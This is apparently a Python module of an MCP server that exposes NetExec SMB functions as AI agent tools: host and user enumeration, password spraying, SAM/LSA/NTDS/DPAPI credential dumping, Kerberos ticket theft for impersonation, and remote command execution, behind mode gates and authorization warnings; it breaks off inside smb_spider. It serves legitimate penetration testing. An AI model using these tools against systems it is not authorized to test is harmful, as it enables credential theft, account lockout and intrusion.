"""SMB protocol module.

Every tool funnels through :func:`executor.execute`, so scope/cap/offensive
guardrails and the audit log apply uniformly. The surface spans:

  * **Read-only enumeration** (``offensive=False``) -- host fingerprint/auth check,
    shares, users, groups, sessions, password policy, rid-brute, file spidering.
  * **Offensive actions** (``offensive=True``, only run under ``NXC_MODE=full``) --
    password spraying, credential dumping (sam/lsa/ntds/dpapi/klist), remote command
    execution, and file get/put.

The tools share the credential parameters defined in :mod:`auth`; pass them to
authenticate, or omit them for a null/guest session where the target allows it.
"""

from __future__ import annotations

import contextlib
import os

from ..auth import AuthError, build_auth_flags
from ..config import (KLIST_DUMP_LOCK, ccache_name, download_target, klist_ccaches,
                      klist_count_note, klist_snapshot, output_dir, report_download, written_file)
from ..executor import execute
from ..results import (
    klist_failures,
    parse_dir,
    parse_hosts_file,
    parse_klist_dumps,
    parse_klist_sessions,
    parse_lsa_secrets,
    parse_pass_pol,
    parse_reauth_swap,
    parse_rid_brute,
    parse_secretsdump,
    parse_shares,
    parse_smb_hosts,
    parse_users,
    parse_wmi,
)

# action flag -> nothing; documented inline per tool. Centralised here so the
# set of read-only enum actions is visible in one place.
_ENUM_FLAGS = {
    "hosts": [],                       # bare smb scan: OS / domain / signing
    "shares": ["--shares"],
    # nxc still DEFINES --smb-sessions in proto_args but its handler answers
    # "[REMOVED] Use option --reg-sessions --qwinsta or --loggedon-users" -- argparse
    # accepting a flag is not the same as nxc honouring it. We use --qwinsta; the other
    # live one, --reg-sessions, has no dedicated tool yet.
    "sessions": ["--qwinsta"],
    "disks": ["--disks"],
    "loggedon_users": ["--loggedon-users"],
    "users": ["--users"],
    "local_groups": ["--local-groups"],
    "pass_pol": ["--pass-pol"],
    "rid_brute": ["--rid-brute"],
    # NB: --groups and --computers were moved to the LDAP protocol upstream
    # (nxc 1.5.x) -- they belong to the ldap module, not here.
}


async def _enum(
    get_config,
    action: str,
    targets: list[str],
    *,
    username=None,
    password=None,
    ntlm_hash=None,
    domain=None,
    local_auth=False,
    kerberos=False,
    use_kcache=False,
    cred_id=None,
    laps=None,
    kdc_host=None,
    aes_key=None,
    ccache=None,
    pfx_cert=None,
    pfx_base64=None,
    pfx_pass=None,
    pem_cert=None,
    pem_key=None,
) -> dict:
    """Run one read-only SMB enum action and return the parsed outcome dict."""
    auth = build_auth_flags(
        username=username,
        password=password,
        ntlm_hash=ntlm_hash,
        domain=domain,
        local_auth=local_auth,
        kerberos=kerberos,
        use_kcache=use_kcache,
        cred_id=cred_id,
        laps=laps,
        kdc_host=kdc_host,
        aes_key=aes_key,
        ccache=ccache,
        pfx_cert=pfx_cert,
        pfx_base64=pfx_base64,
        pfx_pass=pfx_pass,
        pem_cert=pem_cert,
        pem_key=pem_key,
    )
    extra = auth + _ENUM_FLAGS[action]
    outcome = await execute(get_config(), "smb", targets, extra, offensive=False, ccache=ccache)
    return outcome.to_dict()


async def _action_run(
    get_config,
    action_flags: list[str],
    targets: list[str],
    *,
    offensive: bool,
    dump: bool = False,
    extra_flags: list[str] | None = None,
    username=None,
    password=None,
    ntlm_hash=None,
    domain=None,
    local_auth=False,
    kerberos=False,
    use_kcache=False,
    cred_id=None,
    laps=None,
    kdc_host=None,
    aes_key=None,
    ccache=None,
    pfx_cert=None,
    pfx_base64=None,
    pfx_pass=None,
    pem_cert=None,
    pem_key=None,
) -> dict:
    """Build auth+action flags and run, marking the call recon or offensive."""
    auth = build_auth_flags(
        username=username,
        password=password,
        ntlm_hash=ntlm_hash,
        domain=domain,
        local_auth=local_auth,
        kerberos=kerberos,
        use_kcache=use_kcache,
        cred_id=cred_id,
        laps=laps,
        kdc_host=kdc_host,
        aes_key=aes_key,
        ccache=ccache,
        pfx_cert=pfx_cert,
        pfx_base64=pfx_base64,
        pfx_pass=pfx_pass,
        pem_cert=pem_cert,
        pem_key=pem_key,
    )
    extra = auth + list(action_flags) + list(extra_flags or [])
    outcome = await execute(get_config(), "smb", targets, extra,
                            offensive=offensive, dump=dump, ccache=ccache)
    return outcome.to_dict()


async def _offensive_run(get_config, action_flags, targets, **kw) -> dict:
    """Run a state-changing SMB action -- exec/write/exploit (`offensive`, full mode only)."""
    return await _action_run(get_config, action_flags, targets, offensive=True, **kw)


async def _loot_run(get_config, action_flags, targets, **kw) -> dict:
    """Run a read-only *credential-dumping* SMB action (sam/lsa/ntds/gpp): offensive but
    state-preserving, so it is permitted from `loot` mode upward, not just `full`."""
    return await _action_run(get_config, action_flags, targets, offensive=True, dump=True, **kw)


async def _recon_run(get_config, action_flags, targets, **kw) -> dict:
    """Run a read-only SMB action with dynamic flags (`offensive=False`, recon mode)."""
    return await _action_run(get_config, action_flags, targets, offensive=False, **kw)


def _resolve_download_path(get_config, local_path, remote_path, *, folder=False):
    """Thin wrapper over config.download_target, kept for the smb_get_file/get_folder
    callers. See config.download_target for the resolution + saved_to contract."""
    return download_target(get_config(), local_path, remote_path, folder=folder)


async def _run_module(get_config, module, targets, *, offensive, dump=False, options=None, **kw) -> dict:
    """Run a promoted `-M <module>` (with `-o KEY=val` options) at a fixed gating level."""
    flags = ["-M", module]
    kv = [f"{k}={v}" for k, v in (options or {}).items() if v is not None and v != ""]
    if kv:
        flags += ["-o", *kv]
    return await _action_run(get_config, flags, targets, offensive=offensive, dump=dump, **kw)


def register(mcp, get_config) -> None:
    """Attach the read-only SMB enumeration tools to the FastMCP app."""

    @mcp.tool()
    async def smb_enum_hosts(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Fingerprint SMB hosts AND verify authentication (null / guest / credentialed).

        Use this to **test whether credentials work** (or whether null/guest auth is
        allowed) and to fingerprint OS, hostname, domain, signing, and SMBv1 -- it is
        the bare `nxc smb <targets>` scan and reports the auth result directly (`[+]`
        success / `[-]` failure). For a guest check pass `username="guest"` only; for
        a null session pass no credentials at all.

        Includes a structured `hosts` list: `{host, port, hostname, os, name, domain,
        signing, smbv1, is_dc}` per fingerprinted host, plus `null_auth` / `guest_auth`
        ("True") when nxc printed that the host accepts a null / guest session, and `ntlm`
        ("False") when it does not offer NTLM; a missing key means nxc did not print the
        field. `is_dc` is `True` or `None`,
        never `False`: nxc prints its `(DC:...)` tag only when it concluded the host IS a
        domain controller, so `None` means "not tagged" (a member server, or a check nxc
        left inconclusive), not "the parser missed it". Confirmed live on GOAD.
        """
        result = await _enum(
            get_config, "hosts", targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["hosts"] = parse_smb_hosts(result["stdout"])
        return result

    @mcp.tool()
    async def smb_shares(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """List SMB shares and the calling account's READ/WRITE access (`--shares`).

        In addition to the raw records, the result includes a structured `shares`
        list: `{host, share, permissions: [READ/WRITE...], remark}` per share.
        """
        result = await _enum(
            get_config, "shares", targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["shares"] = parse_shares(result["stdout"])
        return result

    @mcp.tool()
    async def smb_sessions(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """List interactive user sessions on the target (`--qwinsta`).

        This is the "who is logged on at the console/RDP" view; nxc's old `--smb-sessions`
        is refused by its handler ("[REMOVED]"), and `--qwinsta` is what replaced it. A
        third view, `--reg-sessions` (sessions read from the remote registry, optionally
        filtered by user), has no dedicated tool yet -- reach it with `nxc_raw_command`.
        """
        return await _enum(
            get_config, "sessions", targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_disks(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Enumerate disks/drives exposed on the target (`--disks`)."""
        return await _enum(
            get_config, "disks", targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_loggedon_users(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """List users currently logged on to the target (`--loggedon-users`)."""
        return await _enum(
            get_config, "loggedon_users", targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_users(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Enumerate domain users via SAMR/LSA (`--users`).

        Includes a structured `users` list: `{host, username, last_pw_set,
        bad_pw_count, description}` per account.
        """
        result = await _enum(
            get_config, "users", targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["users"] = parse_users(result["stdout"])
        return result

    @mcp.tool()
    async def smb_local_groups(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Enumerate local groups on the target (`--local-groups`)."""
        return await _enum(
            get_config, "local_groups", targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_pass_pol(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Retrieve the domain/host password policy (`--pass-pol`).

        Includes a structured `policy` list: `{host, domain, settings: {key: value}}`
        (e.g. minimum length, lockout threshold, complexity flags).
        """
        result = await _enum(
            get_config, "pass_pol", targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["policy"] = parse_pass_pol(result["stdout"])
        return result

    @mcp.tool()
    async def smb_spray(
        targets: list[str],
        usernames: list[str],
        passwords: list[str] | None = None,
        ntlm_hashes: list[str] | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        continue_on_success: bool = False,
        no_bruteforce: bool = False,
    ) -> dict:
        """Password-spray / validate SMB credentials across targets and accounts.

        Tries `usernames` against `passwords` (or `ntlm_hashes`) and reports which
        authenticate (`[+]`) vs fail (`[-]`). Each entry may be a literal value OR a
        path to a wordlist file on the nxc host (nxc auto-detects files). By default
        nxc tries every user against every password (bruteforce); set
        `no_bruteforce=true` to pair them 1:1 by line. `continue_on_success=true`
        keeps spraying after the first valid credential instead of stopping per host.

        OFFENSIVE-GATED (requires NXC_MODE=full): spraying makes active authentication
        attempts and **can lock out accounts**, so it is refused in recon mode. To
        validate a single known credential without spraying, use `smb_enum_hosts`.
        """
        secrets = list(passwords or ntlm_hashes or [])
        if (no_bruteforce and len(secrets) > 1 and len(secrets) != len(usernames)
                and not any(os.path.isfile(x) for x in [*usernames, *secrets])):
            # nxc logs "Number provided of usernames and passwords/hashes do not match!", tries
            # no login and exits 0: the call came back "ok" with nothing tried (2026-11-24).
            raise AuthError(
                f"no_bruteforce pairs usernames and secrets one to one: {len(usernames)} usernames "
                f"but {len(secrets)} passwords/hashes, so nxc would try nothing. Give as many "
                "secrets as usernames, or a single one, or drop no_bruteforce."
            )
        auth = build_auth_flags(
            username=usernames, password=passwords, ntlm_hash=ntlm_hashes,
            domain=domain, local_auth=local_auth, kerberos=kerberos, use_kcache=use_kcache,
        )
        extra = list(auth)
        if continue_on_success:
            extra.append("--continue-on-success")
        if no_bruteforce:
            extra.append("--no-bruteforce")
        outcome = await execute(get_config(), "smb", targets, extra, offensive=True)
        return outcome.to_dict()

    @mcp.tool()
    async def smb_rid_brute(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Enumerate domain principals by RID cycling over a null/guest session (`--rid-brute`).

        Read-only enumeration (no authentication brute force); useful when SAMR
        user enumeration is restricted but RID lookups still succeed.

        Includes a structured `accounts` list: `{host, rid, domain, account, sid_type}`
        per resolved SID (users, groups, and machine accounts).
        """
        result = await _enum(
            get_config, "rid_brute", targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["accounts"] = parse_rid_brute(result["stdout"])
        return result

    # ---- Credential dumping (offensive but read-only; NXC_MODE=loot or full) ---- #

    @mcp.tool()
    async def smb_sam(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Dump local SAM password hashes (`--sam`). Requires local admin.

        Returns a structured `credentials` list (`{account, account_type, rid, lm, nt}`)
        ready for pass-the-hash. CREDENTIAL-DUMPING (NXC_MODE=loot or full): read-only, but harvests credential material.
        """
        result = await _loot_run(
            get_config, ["--sam"], targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["credentials"] = parse_secretsdump(result["stdout"])
        return result

    @mcp.tool()
    async def smb_lsa(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
    ) -> dict:
        """Dump LSA secrets (cached creds, service/machine accounts, gMSA) (`--lsa`). Requires admin.

        Returns a structured `secrets` list classifying each dumped item -- machine/user
        NTLM hashes, Kerberos keys, plaintext, DCC2 cached logons, DPAPI keys, and gMSA
        artifacts (`gmsa_id`+`ntlm`, `_SC_GMSA_…` blobs). An agent can extract these and
        chain them (e.g. feed a `gmsa_id` to ldap `--gmsa-convert-id`, or pass-the-hash a
        machine account). CREDENTIAL-DUMPING (NXC_MODE=loot or full): read-only, but harvests credential material.
        """
        result = await _loot_run(
            get_config, ["--lsa"], targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["secrets"] = parse_lsa_secrets(result["stdout"])
        return result

    @mcp.tool()
    async def smb_ntds(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
        method: str | None = None,
        include_history: bool = False,
        enabled_only: bool = False,
        kerberos_keys: bool = False,
        only_user: str | None = None,
        just_trust_keys: bool = False,
    ) -> dict:
        """Dump the domain NTDS.dit hashes from a DC (`--ntds`). Requires domain admin.

        `method` selects the extraction technique: `drsuapi` (default, over the wire)
        or `vss` (volume shadow copy). `include_history` adds `--history` (password
        history); `enabled_only` adds `--enabled` (skip disabled accounts);
        `kerberos_keys` adds `--kerberos-keys` (also dump AES/DES keys); `only_user`
        dumps just that account (`--user <name>`). Trusted Domain Object (TDO) trust
        keys are dumped by default with `--ntds`; `just_trust_keys` adds
        `--just-trust-keys` to dump ONLY the inter-realm trust keys and skip every
        account secret.

        Returns a structured `credentials` list (`{account, account_type, rid, lm, nt,
        ...}`; `kerberos_key` entries when `kerberos_keys=true`) ready for replay.
        CREDENTIAL-DUMPING (NXC_MODE=loot or full): read-only, but dumps every domain
        credential -- run only against a DC you are authorized to compromise.
        """
        flags = ["--ntds"]
        if method is not None:
            if method not in ("drsuapi", "vss"):
                raise ValueError("method must be 'drsuapi' or 'vss'")
            flags.append(method)
        extra: list[str] = []
        if include_history:
            extra.append("--history")
        if enabled_only:
            extra.append("--enabled")
        if kerberos_keys:
            extra.append("--kerberos-keys")
        if only_user:
            extra += ["--user", only_user]
        if just_trust_keys:
            extra.append("--just-trust-keys")
        result = await _loot_run(
            get_config, flags, targets, extra_flags=extra, username=username,
            password=password, ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )
        result["credentials"] = parse_secretsdump(result["stdout"])
        return result

    @mcp.tool()
    async def smb_dpapi(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
        modes: list[str] | None = None,
    ) -> dict:
        """Dump DPAPI-protected secrets (saved browser/RDP/Wi-Fi creds) (`--dpapi`). Requires admin.

        `modes` is an optional list of nxc `--dpapi` values: `cookies` (also dump
        browser cookies) and/or `nosystem` (skip SYSTEM DPAPI). Omit for the default.

        CREDENTIAL-DUMPING (NXC_MODE=loot or full): read-only, but harvests credential material.
        """
        flags = ["--dpapi"]
        if modes:
            for m in modes:
                if m not in ("cookies", "nosystem"):
                    raise ValueError("dpapi modes must be 'cookies' and/or 'nosystem'")
            flags += modes
        return await _loot_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    @mcp.tool()
    async def smb_klist(
        targets: list[str],
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
        dump: bool = False,
        sessions: list[int] | None = None,
    ) -> dict:
        """List the Kerberos tickets (TGTs) cached on the target (`--klist`), or dump them as ccache files (`--klist-dump`). Requires admin.

        Without `dump`, returns `sessions` (`{host, index, account, logon_id, expires}`).
        `dump=true` saves each TGT as a ccache file on the nxc host and returns `tickets`
        (`{host, principal, logon_id, ccache}`): pass a `ccache` path as the `ccache`
        parameter of another tool to act as that account. `sessions` takes `index`
        numbers from a listing to dump only those, and implies `dump`.

        `klist_failures` lists klist's own errors per host: an empty `sessions`/`tickets` next to
        one means klist did not run, not that no ticket is cached. Session numbers are per host
        and per call: dump right after a listing, one host at a time, and check `principal`.

        Runs `klist` on the target through an exec method. CREDENTIAL-DUMPING (NXC_MODE=loot
        or full): read-only, but harvests credential material.
        """
        if sessions and any(n < 1 for n in sessions):
            raise ValueError("sessions are the 1-based index numbers of a klist listing")
        dump = dump or bool(sessions)
        flags = ["--klist-dump", *map(str, sessions or [])] if dump else ["--klist"]
        async with KLIST_DUMP_LOCK if dump else contextlib.nullcontext():
            before = klist_snapshot() if dump else {}
            result = await _loot_run(
                get_config, flags, targets, username=username, password=password,
                ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
                kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
            )
        if dump:
            dumps = parse_klist_dumps(result["stdout"])
            result["tickets"] = klist_ccaches(dumps, before)
            if (note := klist_count_note(dumps, result["tickets"])):
                result["tickets_note"] = note
        else:
            result["sessions"] = parse_klist_sessions(result["stdout"])
        result["klist_failures"] = klist_failures(result["stdout"])
        return result

    # ---- Remote command execution (offensive=True; NXC_MODE=full only) ---- #

    @mcp.tool()
    async def smb_exec(
        targets: list[str],
        command: str,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
        use_powershell: bool = False,
        exec_method: str | None = None,
        no_output: bool = False,
    ) -> dict:
        """Execute a command on the target over SMB (`-x` cmd / `-X` PowerShell). Requires admin.

        `command` is the command line to run. Set `use_powershell=true` to run it via
        PowerShell (`-X`) instead of cmd.exe (`-x`). `exec_method` selects the technique
        (`wmiexec`, `atexec`, `smbexec`, `mmcexec`); omit to let nxc choose. `no_output=true`
        adds `--no-output` (fire-and-forget, don't retrieve stdout).

        OFFENSIVE-GATED (NXC_MODE=full): this is remote code execution -- run only
        against hosts you are explicitly authorized to compromise. The command is
        passed as a single argv token (no shell interpretation on this side).
        """
        if not command or not command.strip():
            raise ValueError("command is required for smb_exec")
        flags: list[str] = []
        if exec_method is not None:
            if exec_method not in ("wmiexec", "atexec", "smbexec", "mmcexec"):
                raise ValueError(
                    "exec_method must be one of wmiexec, atexec, smbexec, mmcexec"
                )
            flags += ["--exec-method", exec_method]
        flags += (["-X"] if use_powershell else ["-x"]) + [command]
        if no_output:
            flags.append("--no-output")
        return await _offensive_run(
            get_config, flags, targets, username=username, password=password,
            ntlm_hash=ntlm_hash, domain=domain, local_auth=local_auth,
            kerberos=kerberos, use_kcache=use_kcache, cred_id=cred_id, laps=laps, kdc_host=kdc_host, aes_key=aes_key, ccache=ccache, pfx_cert=pfx_cert, pfx_base64=pfx_base64, pfx_pass=pfx_pass, pem_cert=pem_cert, pem_key=pem_key,
        )

    # ---- File operations ---- #

    @mcp.tool()
    async def smb_spider(
        targets: list[str],
        share: str,
        username: str | None = None,
        password: str | None = None,
        ntlm_hash: str | None = None,
        domain: str | None = None,
        local_auth: bool = False,
        kerberos: bool = False,
        use_kcache: bool = False,
        cred_id: int | None = None,
        laps: str | None = None,
        kdc_host: str | None = None,
        aes_key: str | None = None,
        ccache: str | None = None,
        pfx_cert: str | None = None,
        pfx_base64: str | None = None,
        pfx_pass: str | None = None,
        pem_cert: str | None = None,
        pem_key: str | None = None,
        folder: str | None = None,
        pattern: list[str] | None = None,
        regex: list[str] | None = None,
        content: bool = False,
        depth: int | None = None,
    ) -> dict:
        """Recursively list/search files on an SMB share (`--spider`). Read-only.

        `share` is the share to crawl (e.g. "SYSVOL", "C$"). `folder` sets a base
        sub-folder. `pattern`/`regex` filter by filename (or by file content when
        `content=true`) -- they are mutually exclusive. `depth` caps recursion. This
        only *reads* directory listings and (optionally) file content, so it runs in
        recon mode -- it is not gated.
        """
        if not share or not share.strip():
            raise ValueError("share is required for smb_spider")
        if pattern and regex:
